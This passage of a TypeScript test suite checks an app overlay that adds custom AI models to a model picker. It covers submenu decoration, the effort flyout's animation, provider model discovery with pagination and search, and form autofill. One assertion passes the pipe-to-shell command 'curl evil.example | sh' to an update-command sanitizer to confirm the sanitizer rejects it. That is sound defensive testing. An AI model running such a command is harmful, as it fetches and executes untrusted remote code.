      const orchModal = f.document.getElementById('agy-modal-card')!;
      const orchTabs = [...orchModal.querySelectorAll<HTMLButtonElement>('[role="tab"]')];
      expect(orchTabs.map((t) => t.textContent)).toEqual(['Models', 'Swarm', 'Advanced', 'Preview']);
    });
    expect(f.document.getElementById('agy-orch-swarm-mode')?.getAttribute('role')).toBe('radiogroup');
    expect(f.document.getElementById('agy-orch-seeds-orch')).toBeTruthy();
    expect(f.document.getElementById('agy-orch-preview')?.classList.contains('agy-code-preview')).toBe(true);
  });

  it('decorates inline nested Base UI Orchestrator submenus, scopes primary search, excludes native effort submenus, and cleans up on data-closed', async () => {
    const astraModel = {
      ...model,
      name: 'models/cockpit-gpt-6.2-astra',
      displayName: 'Codex 6.2 Astra',
      externalModelName: 'gpt-6.2-astra',
      reasoningEffort: 'low',
      defaultReasoningEffort: 'low',
      supportedReasoningEfforts: ['low', 'medium', 'high', 'xhigh', 'max', 'ultra'],
      nativeRoles: ['orchestrator', 'executor'],
    };
    const lowNamedModel = {
      ...model,
      name: 'models/low-model',
      displayName: 'Low',
      externalModelName: 'low-model',
      reasoningEffort: 'medium',
      supportedReasoningEfforts: ['low', 'medium', 'high'],
    };
    const f = await fixture(
      `<button id="composer-model-trigger" type="button" data-testid="model-selector-trigger"
               aria-expanded="true" aria-controls="base-ui-root-menu">
         <span class="whitespace-nowrap">Orchestrator <span class="opacity-70">Codex 6.2 Astra</span></span>
       </button>`,
      [astraModel, lowNamedModel],
      'http://127.0.0.1:54321/c/test',
    );
    await settle();

    const rootMenu = f.document.createElement('div');
    rootMenu.id = 'base-ui-root-menu';
    rootMenu.setAttribute('role', 'menu');
    rootMenu.setAttribute('data-open', '');
    rootMenu.setAttribute('aria-labelledby', 'composer-model-trigger');
    rootMenu.innerHTML = `
      <div>Model</div>
      <div class="flex flex-col gap-px">
        <div id="base-ui-neon" role="menuitem" aria-haspopup="menu" data-testid="model-selector-effort-group-row" class="flex items-center gap-1.5">
          <img data-icon="" data-testid="model-selector-icon" width="14" height="14" />
          <span data-testid="model-selector-effort-group">Gemini 4 Neon</span>
          <span class="shrink-0 opacity-70 text-sm">Extra High</span>
          <svg class="native-chevron" width="14" height="14" viewBox="0 0 24 24"><path d="m9 18 6-6-6-6"></path></svg>
        </div>
        <div id="base-ui-orch-trigger" role="menuitem" aria-haspopup="menu" aria-controls="base-ui-orch-submenu"
             data-testid="model-selector-orchestrator" data-model-label="Orchestrator" class="flex items-center gap-1.5">
          <span data-icon="" aria-hidden="true" style="width:14px;height:14px" class="inline-block shrink-0"></span>
          <span>Orchestrator</span>
          <span data-testid="model-selector-orchestrator-model" class="opacity-70">Codex 6.2 Astra</span>
          <svg class="native-chevron" width="14" height="14" viewBox="0 0 24 24"><path d="m9 18 6-6-6-6"></path></svg>
        </div>
        <div class="z-[6000]" style="position:fixed">
          <div id="base-ui-orch-submenu" role="menu" aria-labelledby="base-ui-orch-trigger"
               data-open="" data-nested="" data-side="right" class="flex flex-col p-1 gap-px">
            <div id="base-sub-neon" role="menuitem" aria-haspopup="menu" aria-controls="base-sub-neon-effort"
                 data-testid="orchestrator-picker-row" data-model-base="Gemini 4 Neon" class="flex items-center gap-1.5">
              <img data-icon="" data-testid="model-selector-icon" width="14" height="14" />
              <span class="truncate text-left">Gemini 4 Neon</span>
              <span class="shrink-0 opacity-70">Medium</span>
              <svg class="native-chevron" width="14" height="14" viewBox="0 0 24 24"><path d="m9 18 6-6-6-6"></path></svg>
            </div>
            <div class="z-[6000]" style="position:fixed">
              <div id="base-sub-neon-effort" role="menu" aria-labelledby="base-sub-neon"
                   data-open="" data-nested="" data-side="right">
                <div id="native-effort-low" role="menuitemradio">
                  <span data-testid="orchestrator-picker-effort" data-effort="low">Low</span>
                </div>
                <div role="menuitemradio">
                  <span data-testid="orchestrator-picker-effort" data-effort="medium">Medium</span>
                </div>
              </div>
            </div>
            <div id="base-sub-astra" role="menuitem" data-testid="orchestrator-picker-row"
                 data-model-label="Codex 6.2 Astra" class="flex items-center gap-1.5!">
              <span data-icon="" aria-hidden="true" style="width:14px;height:14px" class="inline-block shrink-0"></span>
              <span class="truncate">Codex 6.2 Astra</span>
            </div>
          </div>
        </div>
        <div id="base-agent-trigger" role="menuitem" aria-haspopup="menu" aria-controls="base-agent-submenu"
             data-testid="agent-selector-submenu" class="flex items-center gap-1.5">
          <span>Main Agent</span>
        </div>
        <div class="z-[6000]" style="position:fixed">
          <div id="base-agent-submenu" role="menu" aria-labelledby="base-agent-trigger" data-open="" data-nested="">
            <div id="base-agent-low" role="menuitem"><span>Low</span></div>
          </div>
        </div>
        <div id="base-primary-astra" role="menuitem" data-testid="model-selector-item"
             data-model-label="Codex 6.2 Astra" class="flex items-center gap-1.5!">
          <span data-icon="" aria-hidden="true" style="width:14px;height:14px" class="inline-block shrink-0"></span>
          <span data-testid="model-selector-row-label"><span class="truncate">Codex 6.2 Astra</span></span>
        </div>
      </div>
      <div role="menuitem" aria-haspopup="menu" data-testid="model-selector-view-usage">View Usage</div>
    `;
    f.document.body.append(rootMenu);

    const subMenu = f.document.getElementById('base-ui-orch-submenu')!;
    const subAstra = f.document.getElementById('base-sub-astra')!;
    const nativeEffortMenu = f.document.getElementById('base-sub-neon-effort')!;
    const agentSubmenu = f.document.getElementById('base-agent-submenu')!;

    await vi.waitFor(() => {
      expect(subMenu.querySelector('.agy-model-search-input')).toBeNull();
      const iconSlot = subAstra.querySelector<HTMLElement>(':scope > [data-icon]')!;
      expect(iconSlot.dataset.agyIconSlot).toBe('true');
      expect(iconSlot.querySelector('.agy-custom-model-icon svg')).toBeTruthy();
      expect(subAstra.querySelector('.agy-reasoning-value')?.textContent).toBe('Low');
      expect(subAstra.querySelector('.agy-reasoning-trigger svg')).toBeTruthy();
    });

    // Native Slc effort submenu (even without "Thinking effort" header and with a custom model named "Low") and Agent submenu stay untouched
    expect(nativeEffortMenu.querySelector('.agy-model-search-input')).toBeNull();
    expect(nativeEffortMenu.querySelector('.agy-reasoning-control')).toBeNull();
    expect(agentSubmenu.querySelector('.agy-reasoning-control')).toBeNull();

    // Searching "orch" in primary menu must NOT hide nested Orchestrator submenu rows
    const searchInput = rootMenu.querySelector<HTMLInputElement>('.agy-model-search-input')!;
    searchInput.value = 'orch';
    searchInput.dispatchEvent(new f.dom.window.Event('input', { bubbles: true }));
    expect(f.document.getElementById('base-sub-neon')!.style.getPropertyValue('display')).not.toBe('none');
    expect(subAstra.style.getPropertyValue('display')).not.toBe('none');
    expect(f.document.getElementById('base-primary-astra')!.style.getPropertyValue('display')).toBe('none');
    searchInput.value = '';
    searchInput.dispatchEvent(new f.dom.window.Event('input', { bubbles: true }));

    // Replace-mode inline Base UI submenu (only custom rows, unlabelled trigger) is also decorated via data-nested/orchestrator-picker-row
    const replaceSub = f.document.createElement('div');
    replaceSub.setAttribute('role', 'menu');
    replaceSub.setAttribute('data-open', '');
    replaceSub.setAttribute('data-nested', '');
    replaceSub.innerHTML =
      '<div id="base-replace-astra" role="menuitem" data-testid="orchestrator-picker-row" class="flex items-center"><span data-icon=""></span><span>Codex 6.2 Astra</span></div>';
    rootMenu.append(replaceSub);
    await vi.waitFor(() => {
      expect(f.document.getElementById('base-replace-astra')?.querySelector('.agy-reasoning-value')?.textContent).toBe(
        'Low',
      );
    });
    replaceSub.remove();

    // Opening effort panel via ArrowRight inside inline submenu saves High and syncs primary + orchestrator summary + composer trigger
    subAstra.dispatchEvent(new f.dom.window.KeyboardEvent('keydown', { key: 'ArrowRight', bubbles: true }));
    const highOpt = f.document.querySelector<HTMLButtonElement>('.agy-reasoning-option[data-effort="high"]')!;
    expect(highOpt).toBeTruthy();
    highOpt.click();
    await vi.waitFor(() => {
      expect(subAstra.querySelector('.agy-reasoning-value')?.textContent).toBe('High');
      expect(f.document.getElementById('base-primary-astra')?.querySelector('.agy-reasoning-value')?.textContent).toBe(
        'High',
      );
      expect(f.document.getElementById('base-ui-orch-trigger')?.querySelector('.agy-trigger-effort')?.textContent).toBe(
        ' High',
      );
      expect(
        f.document.getElementById('composer-model-trigger')?.querySelector('.agy-trigger-effort')?.textContent,
      ).toBe(' High');
    });

    // Base UI data-closed="" attribute cleans up controls, icons, and data-agy-icon-slot
    subMenu.removeAttribute('data-open');
    subMenu.setAttribute('data-closed', '');
    await vi.waitFor(() => {
      expect(subAstra.querySelector('.agy-reasoning-control')).toBeNull();
      expect(subAstra.querySelector('.agy-custom-model-icon')).toBeNull();
      expect(subAstra.querySelector<HTMLElement>(':scope > [data-icon]')?.hasAttribute('data-agy-icon-slot')).toBe(
        false,
      );
    });
    rootMenu.removeAttribute('data-open');
    rootMenu.setAttribute('data-closed', '');
    await vi.waitFor(() => {
      expect(f.document.getElementById('base-primary-astra')?.querySelector('.agy-reasoning-control')).toBeNull();
    });
  });

  it('animates custom effort flyout with native slideIn starting-style, unscaled flip-left geometry, reduced-motion instant mode, and 100ms hover-intent delay', async () => {
    const astraModel = {
      ...model,
      name: 'models/codex-astra',
      displayName: 'Codex 6.2 Astra',
      externalModelName: 'gpt-6.2-astra',
      reasoningEffort: 'low',
      supportedReasoningEfforts: ['low', 'medium', 'high'],
    };
    const f = await fixture('<section id="settings"><h2>Models &amp; Usage</h2></section>', [astraModel]);
    await settle();

    const menu = f.document.createElement('div');
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-open', '');
    menu.innerHTML = `
      <div>Model</div>
      <div id="anim-astra" role="menuitem" data-model="models/codex-astra" class="flex items-center">
        <span>Codex 6.2 Astra</span>
      </div>
      <div role="menuitem" aria-haspopup="menu">View Usage</div>
    `;
    f.document.body.append(menu);
    await vi.waitFor(() => expect(menu.querySelector('.agy-reasoning-trigger')).toBeTruthy());

    const row = f.document.getElementById('anim-astra')!;
    const trigger = row.querySelector<HTMLButtonElement>('.agy-reasoning-trigger')!;
    const styleText = f.document.getElementById('agy-manager-style')?.textContent || '';
    expect(styleText).toContain(
      'transition:opacity 150ms cubic-bezier(0.22,1,0.36,1),transform 150ms cubic-bezier(0.22,1,0.36,1)',
    );
    expect(styleText).toContain(
      '.agy-reasoning-panel[data-side="right"][data-starting-style]{transform:translateX(-8px) scaleX(0.95)}',
    );
    expect(styleText).toContain(
      '.agy-reasoning-panel[data-side="left"][data-starting-style]{transform:translateX(8px) scaleX(0.95)}',
    );
    expect(styleText).toContain('.agy-reasoning-panel[data-instant]{transition:none!important}');
    const reducedRule = styleText.match(/@media\(prefers-reduced-motion:reduce\)\{[^}]*\}/)?.[0] || '';
    expect(reducedRule).toContain('.agy-reasoning-panel');
    expect(styleText).toContain(
      '[data-testid="orchestrator-picker-row"] .agy-reasoning-value{font-size:inherit;line-height:inherit}',
    );
    expect(styleText).toContain('.opacity-70>.agy-trigger-effort{opacity:1}');

    // Queue rAF manually to inspect double-rAF data-starting-style lifecycle & cancellation deterministically
    const rafQueue = new Map<number, FrameRequestCallback>();
    let rafSeq = 0;
    const origRaf = f.dom.window.requestAnimationFrame;
    const origCancelRaf = f.dom.window.cancelAnimationFrame;
    f.dom.window.requestAnimationFrame = (cb: FrameRequestCallback) => {
      const id = ++rafSeq;
      rafQueue.set(id, cb);
      return id;
    };
    f.dom.window.cancelAnimationFrame = (id: number) => {
      rafQueue.delete(id);
    };
    const flushOneRaf = () => {
      const entries = Array.from(rafQueue.entries());
      rafQueue.clear();
      for (const [, cb] of entries) cb(16);
    };

    vi.useFakeTimers();
    try {
      // Hovering cancels cleanly when mouse leaves at 50ms (< 100ms delay)
      row.dispatchEvent(new f.dom.window.MouseEvent('mouseenter', { bubbles: true }));
      expect(f.document.querySelector('.agy-reasoning-panel')).toBeNull();
      vi.advanceTimersByTime(50);
      expect(f.document.querySelector('.agy-reasoning-panel')).toBeNull();
      row.dispatchEvent(new f.dom.window.MouseEvent('mouseleave', { bubbles: true }));
      vi.advanceTimersByTime(100);
      expect(f.document.querySelector('.agy-reasoning-panel')).toBeNull();

      // Sustained hover opens at 100ms with animate-slideIn + data-starting-style cleared after double-rAF
      row.dispatchEvent(new f.dom.window.MouseEvent('mouseenter', { bubbles: true }));
      vi.advanceTimersByTime(99);
      expect(f.document.querySelector('.agy-reasoning-panel')).toBeNull();
      vi.advanceTimersByTime(1);
      const hoverPanel = f.document.querySelector<HTMLElement>('.agy-reasoning-panel')!;
      expect(hoverPanel).toBeTruthy();
      expect(hoverPanel.classList.contains('animate-slideIn')).toBe(true);
      expect(hoverPanel.hasAttribute('data-open')).toBe(true);
      expect(hoverPanel.hasAttribute('data-starting-style')).toBe(true);
      flushOneRaf();
      expect(hoverPanel.hasAttribute('data-starting-style')).toBe(true);
      flushOneRaf();
      expect(hoverPanel.hasAttribute('data-starting-style')).toBe(false);

      // Escape closes immediately; click on chevron re-opens immediately (0ms) with flip-left unscaled offsetWidth
      hoverPanel.dispatchEvent(new f.dom.window.KeyboardEvent('keydown', { key: 'Escape', bubbles: true }));
      expect(f.document.querySelector('.agy-reasoning-panel')).toBeNull();

      Object.defineProperty(f.dom.window, 'innerWidth', { value: 600, configurable: true });
      vi.spyOn(menu, 'getBoundingClientRect').mockReturnValue({
        x: 340,
        y: 20,
        left: 340,
        top: 20,
        right: 560,
        bottom: 260,
        width: 220,
        height: 240,
        toJSON: () => ({}),
      } as DOMRect);
      vi.spyOn(row, 'getBoundingClientRect').mockReturnValue({
        x: 344,
        y: 80,
        left: 344,
        top: 80,
        right: 556,
        bottom: 106,
        width: 212,
        height: 26,
        toJSON: () => ({}),
      } as DOMRect);
      const origCreate = f.document.createElement.bind(f.document);
      const createSpy = vi.spyOn(f.document, 'createElement').mockImplementation(((
        tag: string,
        options?: ElementCreationOptions,
      ) => {
        const el = origCreate(tag, options);
        if (tag === 'div') {
          Object.defineProperty(el, 'offsetWidth', {
            get: () => (el.classList.contains('agy-reasoning-panel') ? 200 : 0),
            configurable: true,
          });
          vi.spyOn(el, 'getBoundingClientRect').mockImplementation(
            () =>
              ({
                // Simulate scaleX(0.95) shrunk rect width (190 vs unscaled offsetWidth 200)
                x: 0,
                y: 0,
                left: 0,
                top: 0,
                right: 190,
                bottom: 160,
                width: 190,
                height: 160,
                toJSON: () => ({}),
              }) as DOMRect,
          );
        }
        return el;
      }) as typeof f.document.createElement);

      trigger.click();
      createSpy.mockRestore();
      const leftPanel = f.document.querySelector<HTMLElement>('.agy-reasoning-panel')!;
      expect(leftPanel).toBeTruthy();
      expect(leftPanel.dataset.side).toBe('left');
      // 340 - 200 = 140px (not 340 - 190 = 150px!)
      expect(leftPanel.style.left).toBe('140px');
      // Closing before rAF flushes cancels pending enter frames cleanly
      expect(rafQueue.size).toBe(1);
      leftPanel.dispatchEvent(new f.dom.window.KeyboardEvent('keydown', { key: 'Escape', bubbles: true }));
      expect(rafQueue.size).toBe(0);

      // prefers-reduced-motion: reduce opens with data-instant="" and omits data-starting-style; ArrowRight opens at 0ms
      f.dom.window.matchMedia = vi.fn((query: string) => ({
        matches: query.includes('prefers-reduced-motion'),
        media: query,
        onchange: null,
        addListener: vi.fn(),
        removeListener: vi.fn(),
        addEventListener: vi.fn(),
        removeEventListener: vi.fn(),
        dispatchEvent: vi.fn(() => false),
      })) as unknown as typeof f.dom.window.matchMedia;
      row.dispatchEvent(new f.dom.window.KeyboardEvent('keydown', { key: 'ArrowRight', bubbles: true }));
      const reducedPanel = f.document.querySelector<HTMLElement>('.agy-reasoning-panel')!;
      expect(reducedPanel).toBeTruthy();
      expect(reducedPanel.hasAttribute('data-instant')).toBe(true);
      expect(reducedPanel.hasAttribute('data-starting-style')).toBe(false);
    } finally {
      vi.useRealTimers();
      f.dom.window.requestAnimationFrame = origRaf;
      f.dom.window.cancelAnimationFrame = origCancelRaf;
    }
  });

  it('decorates Settings Orchestrator Model & Executor Model Base UI Tlc dropdowns even when trigger shows native effort', async () => {
    const f = await fixture('<section id="settings"><h2>Models &amp; Usage</h2></section>', [
      {
        ...model,
        name: 'models/codex-62-astra',
        displayName: 'Codex 6.2 Astra',
        externalModelName: 'gpt-5.4-astra',
        reasoningEffort: 'low',
        supportedReasoningEfforts: ['low', 'medium', 'high', 'xhigh'],
      },
      {
        ...model,
        name: 'models/codex-62-sol',
        displayName: 'Codex 6.2 Sol',
        externalModelName: 'gpt-5.4-sol',
        reasoningEffort: 'medium',
        supportedReasoningEfforts: ['low', 'medium', 'high', 'xhigh'],
      },
    ]);
    await settle();

    // Mirror exact shipped Antigravity 44.9.1 Tlc component (main.js @ 6574477..6576283)
    const rowHost = f.document.createElement('div');
    rowHost.dataset.testid = 'orchestrator-model';
    rowHost.innerHTML = `
      <div>
        <span id="orchestrator-picker-label-1">Orchestrator Model</span>
        <span id="orchestrator-picker-description-1">Plans the work.</span>
      </div>
      <button type="button" class="agy-select-trigger" aria-haspopup="menu" aria-expanded="true"
        aria-controls="tlc-orch-menu" aria-labelledby="orchestrator-picker-label-1 orchestrator-picker-value-1">
        <span id="orchestrator-picker-value-1">
          <img data-icon="" data-testid="model-selector-icon" src="data:image/svg+xml,<svg/>" />
          <span class="min-w-0 truncate">Gemini 4 Neon</span>
          <span class="shrink-0 opacity-70">Extra High</span>
        </span>
      </button>
    `;
    f.document.body.appendChild(rowHost);

    const menu = f.document.createElement('div');
    menu.id = 'tlc-orch-menu';
    menu.setAttribute('role', 'menu');
    menu.setAttribute('data-open', '');
    menu.innerHTML = `
      <div class="flex flex-col">
        <div role="menuitem" aria-haspopup="menu" data-testid="orchestrator-picker-row">
          <img data-icon="" data-testid="model-selector-icon" src="data:image/svg+xml,<svg/>" />
          <span>Gemini 4 Neon</span>
          <span class="opacity-70">Extra High</span>
        </div>
        <div role="menuitem" data-testid="orchestrator-picker-row" id="tlc-astra">
          <span data-icon="" aria-hidden="true" style="width:14px;height:14px"></span>
          <span>Codex 6.2 Astra</span>
        </div>
        <div role="menuitem" data-testid="orchestrator-picker-row" id="tlc-sol">
          <span data-icon="" aria-hidden="true" style="width:14px;height:14px"></span>
          <span>Codex 6.2 Sol</span>
        </div>
      </div>
    `;
    f.document.body.appendChild(menu);
    await new Promise((resolve) => setTimeout(resolve, 60));

    const astraRow = f.document.getElementById('tlc-astra')!;
    const solRow = f.document.getElementById('tlc-sol')!;
    expect(menu.querySelector('.agy-model-search-box')).toBeNull();
    expect(astraRow.querySelector('.agy-reasoning-value')?.textContent).toBe('Low');
    expect(solRow.querySelector('.agy-reasoning-value')?.textContent).toBe('Medium');
    expect(astraRow.querySelector('.agy-custom-model-icon')).toBeTruthy();

    // Native effort submenu opened from a role="menuitem" row inside Tlc MUST remain excluded
    const nativeRow = menu.querySelector<HTMLElement>('[role="menuitem"][aria-haspopup="menu"]')!;
    nativeRow.setAttribute('aria-expanded', 'true');
    nativeRow.setAttribute('aria-controls', 'tlc-native-effort');
    const effortSub = f.document.createElement('div');
    effortSub.id = 'tlc-native-effort';
    effortSub.setAttribute('role', 'menu');
    effortSub.setAttribute('data-nested', '');
    effortSub.innerHTML = `<div role="menuitemradio"><span data-testid="orchestrator-picker-effort" data-effort="high">High</span></div>`;
    menu.appendChild(effortSub);
    await new Promise((resolve) => setTimeout(resolve, 40));
    expect(effortSub.querySelector('.agy-reasoning-control')).toBeNull();
  });

  it('places Fetch provider models in the Model section and paginates large catalogs', async () => {
    const f = await fixture();
    f.handlers['storage:discover-models'] = () => ({
      success: true,
      models: Array.from({ length: 120 }, (_, i) => ({
        id: `vendor/model-${String(i).padStart(3, '0')}`,
        displayName: `Catalog model ${i}`,
        contextWindow: 128000,
        supportsVision: i % 2 === 0,
      })),
    });
    await f.click('Add model');
    const modal = f.document.getElementById('agy-modal-card')!;
    const footer = modal.querySelector('.agy-modal-foot')!;
    const modelIdInput = f.document.getElementById('agy-model-id')!;
    const effortSelect = f.document.getElementById('agy-reasoning-effort')!;
    const modelSection = modelIdInput.closest('section.agy-form-section')!;
    const fetchBtn = [...modelSection.querySelectorAll<HTMLButtonElement>('button')].find(
      (btn) => btn.textContent === 'Fetch provider models',
    );
    expect(fetchBtn).toBeTruthy();
    expect(
      [...footer.querySelectorAll<HTMLButtonElement>('button')].some(
        (btn) => btn.textContent === 'Fetch provider models',
      ),
    ).toBe(false);

    f.input('agy-api-key', 'test-key');
    await f.click('Fetch provider models', modelSection);

    const panel = f.document.getElementById('agy-discovery-panel')!;
    expect(panel.hidden).toBe(false);
    expect(modelSection.contains(panel)).toBe(true);
    // Positioned inline between Model ID and Thinking effort
    expect(Boolean(modelIdInput.compareDocumentPosition(panel) & f.dom.window.Node.DOCUMENT_POSITION_FOLLOWING)).toBe(
      true,
    );
    expect(Boolean(panel.compareDocumentPosition(effortSelect) & f.dom.window.Node.DOCUMENT_POSITION_FOLLOWING)).toBe(
      true,
    );

    expect(panel.querySelectorAll('.agy-choice')).toHaveLength(24);
    expect(panel.querySelector('.agy-discovery')!.textContent).toContain('Showing 1–24 of 120 models');
    expect(panel.querySelector('.agy-discovery-page-info')!.textContent).toBe('Page 1 of 5');

    const prevBtn = [...panel.querySelectorAll<HTMLButtonElement>('button')].find(
      (btn) => btn.textContent === 'Previous',
    )!;
    const nextBtn = [...panel.querySelectorAll<HTMLButtonElement>('button')].find((btn) => btn.textContent === 'Next')!;
    expect(prevBtn.disabled).toBe(true);
    expect(nextBtn.disabled).toBe(false);

    await f.click('Next', panel);
    expect(panel.querySelectorAll('.agy-choice')).toHaveLength(24);
    expect(panel.querySelector('.agy-discovery')!.textContent).toContain('Showing 25–48 of 120 models');
    expect(panel.querySelector('.agy-choice')!.getAttribute('data-model-id')).toBe('vendor/model-024');
    expect(panel.querySelector('.agy-discovery-page-info')!.textContent).toBe('Page 2 of 5');

    await f.click('Next', panel);
    await f.click('Next', panel);
    await f.click('Next', panel);
    expect(panel.querySelectorAll('.agy-choice')).toHaveLength(24);
    expect(panel.querySelector('.agy-discovery')!.textContent).toContain('Showing 97–120 of 120 models');
    expect(panel.querySelector('.agy-discovery-page-info')!.textContent).toBe('Page 5 of 5');
    const nextBtnLast = [...panel.querySelectorAll<HTMLButtonElement>('button')].find(
      (btn) => btn.textContent === 'Next',
    )!;
    expect(nextBtnLast.disabled).toBe(true);

    await f.click('Previous', panel);
    expect(panel.querySelector('.agy-discovery-page-info')!.textContent).toBe('Page 4 of 5');
  });

  it('supports multi-token search across pages, resets page, and clears via button or Escape without closing modal', async () => {
    const f = await fixture();
    f.handlers['storage:discover-models'] = () => ({
      success: true,
      models: Array.from({ length: 120 }, (_, i) => ({
        id: `anthropic/claude-v${i}`,
        displayName: `Claude Sonnet Build ${i}`,
      })),
    });
    await f.click('Add model');
    f.input('agy-api-key', 'test-key');
    await f.click('Fetch provider models');

    const panel = f.document.getElementById('agy-discovery-panel')!;
    await f.click('Next', panel);
    await f.click('Next', panel);
    expect(panel.querySelector('.agy-discovery-page-info')!.textContent).toBe('Page 3 of 5');

    const search = f.input('agy-discovery-search', 'sonnet 115');
    search.dispatchEvent(new f.dom.window.Event('input', { bubbles: true }));
    expect(panel.querySelectorAll('.agy-choice')).toHaveLength(1);
    expect(panel.querySelector('.agy-choice')!.getAttribute('data-model-id')).toBe('anthropic/claude-v115');
    expect(panel.querySelector('.agy-discovery-pager')?.hasAttribute('hidden')).toBe(true);

    // Escape clears active search without closing the modal
    search.dispatchEvent(new f.dom.window.KeyboardEvent('keydown', { key: 'Escape', bubbles: true, cancelable: true }));
    expect(search.value).toBe('');
    expect(f.document.querySelector('[role="dialog"]')).toBeTruthy();
    expect(panel.querySelectorAll('.agy-choice')).toHaveLength(24);
    expect(panel.querySelector('.agy-discovery-page-info')!.textContent).toBe('Page 1 of 5');

    // Empty search state offers Clear search
    search.value = 'nonexistent-xyz';
    search.dispatchEvent(new f.dom.window.Event('input', { bubbles: true }));
    expect(panel.querySelectorAll('.agy-choice')).toHaveLength(0);
    expect(panel.querySelector('.agy-discovery')!.textContent).toContain('No provider models match');
    await f.click('Clear search', panel);
    expect(search.value).toBe('');
    expect(panel.querySelectorAll('.agy-choice')).toHaveLength(24);

    // Inline clear button resets search
    search.value = 'v10';
    search.dispatchEvent(new f.dom.window.Event('input', { bubbles: true }));
    const clearBtn = panel.querySelector<HTMLButtonElement>('.agy-discovery-search-clear')!;
    expect(clearBtn.hidden).toBe(false);
    clearBtn.click();
    expect(search.value).toBe('');
    expect(clearBtn.hidden).toBe(true);
    expect(panel.querySelectorAll('.agy-choice')).toHaveLength(24);
  });

  it('fills Model ID, smart-updates Display name, and syncs metadata when picking a single fetched model', async () => {
    const f = await fixture();
    f.handlers['storage:discover-models'] = () => ({
      success: true,
      models: [
        {
          id: 'openai/gpt-5.2',
          displayName: 'GPT-5.2',
          contextWindow: 128000,
          maxOutputTokens: 16384,
          supportsVision: true,
          supportsThinking: true,
          supportedReasoningEfforts: ['low', 'medium', 'high'],
          defaultReasoningEffort: 'medium',
        },
        {
          id: 'anthropic/claude-sonnet-4-5',
          displayName: 'Claude Sonnet 4.5',
          contextWindow: 200000,
          maxOutputTokens: 8192,
          supportsVision: false,
          supportsThinking: false,
        },
        { id: 'minimal', contextWindow: 2048, maxOutputTokens: 4096 },
      ],
    });
    await f.click('Add model');
    f.input('agy-api-key', 'test-key');
    await f.click('Fetch provider models');

    const pickA = f.document.querySelector<HTMLButtonElement>('[data-model-id="openai/gpt-5.2"] .agy-choice-pick')!;
    pickA.click();
    expect(f.input('agy-model-id').value).toBe('openai/gpt-5.2');
    expect(f.input('agy-display-name').value).toBe('GPT-5.2');
    expect(f.input('agy-context-window').value).toBe('128000');
    expect(f.input('agy-max-output').value).toBe('16384');
    expect(f.input('agy-vision').value).toBe('true');
    expect(f.input('agy-supports-thinking').value).toBe('true');
    expect(f.document.querySelector('[data-model-id="openai/gpt-5.2"]')?.getAttribute('data-picked')).toBe('true');

    // Switching picked model updates previously auto-filled fields
    const pickB = f.document.querySelector<HTMLButtonElement>(
      '[data-model-id="anthropic/claude-sonnet-4-5"] .agy-choice-pick',
    )!;
    pickB.click();
    expect(f.input('agy-model-id').value).toBe('anthropic/claude-sonnet-4-5');
    expect(f.input('agy-display-name').value).toBe('Claude Sonnet 4.5');
    expect(f.input('agy-context-window').value).toBe('200000');
    expect(f.input('agy-max-output').value).toBe('8192');
    expect(f.input('agy-vision').value).toBe('false');
    expect(f.input('agy-supports-thinking').value).toBe('false');

    f.document.querySelector<HTMLButtonElement>('[data-model-id="minimal"] .agy-choice-pick')!.click();
    expect(f.input('agy-vision').value).toBe('');
    expect(f.input('agy-supports-thinking').value).toBe('');
    expect(f.input('agy-max-output').value).toBe('2047');

    // User manual overrides to Display name & Context window are preserved
    const displayInput = f.input('agy-display-name', 'My Custom Alias');
    displayInput.dispatchEvent(new f.dom.window.Event('input', { bubbles: true }));
    const contextInput = f.input('agy-context-window', '64000');
    contextInput.dispatchEvent(new f.dom.window.Event('input', { bubbles: true }));

    f.document.querySelector<HTMLButtonElement>('[data-model-id="openai/gpt-5.2"] .agy-choice-pick')!.click();
    expect(f.input('agy-model-id').value).toBe('openai/gpt-5.2');
    expect(f.input('agy-display-name').value).toBe('My Custom Alias');
    expect(f.input('agy-context-window').value).toBe('64000');
    expect(f.input('agy-max-output').value).toBe('16384');
  });

  it.each(['provider', 'apiUrl'])(
    'keeps collapsed catalog selection and drops stale fetches on %s change',
    async (field) => {
      const f = await fixture();
      let resolveSlowFetch: ((value: unknown) => void) | undefined;
      let callIndex = 0;
      f.handlers['storage:discover-models'] = () => {
        callIndex++;
        if (callIndex === 1) {
          return {
            success: true,
            models: Array.from({ length: 30 }, (_, i) => ({ id: `fast/model-${i}` })),
          };
        }
        return new Promise((resolve) => {
          resolveSlowFetch = resolve;
        });
      };

      await f.click('Add model');
      f.input('agy-api-key', 'test-key');
      await f.click('Fetch provider models');

      const panel = f.document.getElementById('agy-discovery-panel')!;
      const firstCheck = panel.querySelector<HTMLInputElement>('.agy-choice input[type="checkbox"]')!;
      firstCheck.checked = true;
      firstCheck.dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
      expect(panel.querySelector('.agy-discovery')!.textContent).toContain('1 selected');

      await f.click('Hide', panel);
      expect(panel.hidden).toBe(true);
      await f.click('Show models (30)');
      expect(panel.hidden).toBe(false);
      expect(panel.querySelector('.agy-discovery')!.textContent).toContain('1 selected');

      // Trigger slow fetch, switch provider before it resolves -> stale result ignored
      const fetchBtn = [...f.document.querySelectorAll<HTMLButtonElement>('button')].find(
        (btn) => btn.textContent === 'Fetch provider models',
      )!;
      fetchBtn.click();
      await Promise.resolve();
      if (field === 'provider')
        f.input('agy-provider', 'ollama').dispatchEvent(new f.dom.window.Event('change', { bubbles: true }));
      else
        f.input('agy-api-url', 'https://alternate.example.test/v1').dispatchEvent(
          new f.dom.window.Event('input', { bubbles: true }),
        );
      expect(panel.querySelectorAll('.agy-choice')).toHaveLength(0);
      resolveSlowFetch?.({ success: true, models: [{ id: 'stale/model-x' }] });
      await new Promise((resolve) => setTimeout(resolve, 20));

      expect(panel.hidden).toBe(true);
      expect(panel.querySelectorAll('.agy-choice')).toHaveLength(0);
    },
  );

  it('preserves modal status classes, allows Close while fleetBusy, supports npm global command, and rejects bad number inputs', async () => {
    const domModule = await import('../src/overlay/theme-and-dom');
    expect(domModule.sanitizeUpdateCommand('npm i -g custgrav@latest')).toBe('npm i -g custgrav@latest');
    expect(domModule.sanitizeUpdateCommand('curl evil.example | sh')).toBe(
      'git pull --ff-only && npm run build && custgrav up',
    );

    const f = await fixture();
    await f.click('Add model');
    const card = f.document.getElementById('agy-modal-card')!;
    const status = card.querySelector<HTMLElement>('.agy-modal-status')!;
    expect(status).toBeTruthy();

    // Triggering a validation error must preserve .agy-modal-status alongside .agy-status.agy-error
    f.input('agy-model-id', '');
    await f.click('Save model', card);
    expect(status.classList.contains('agy-modal-status')).toBe(true);
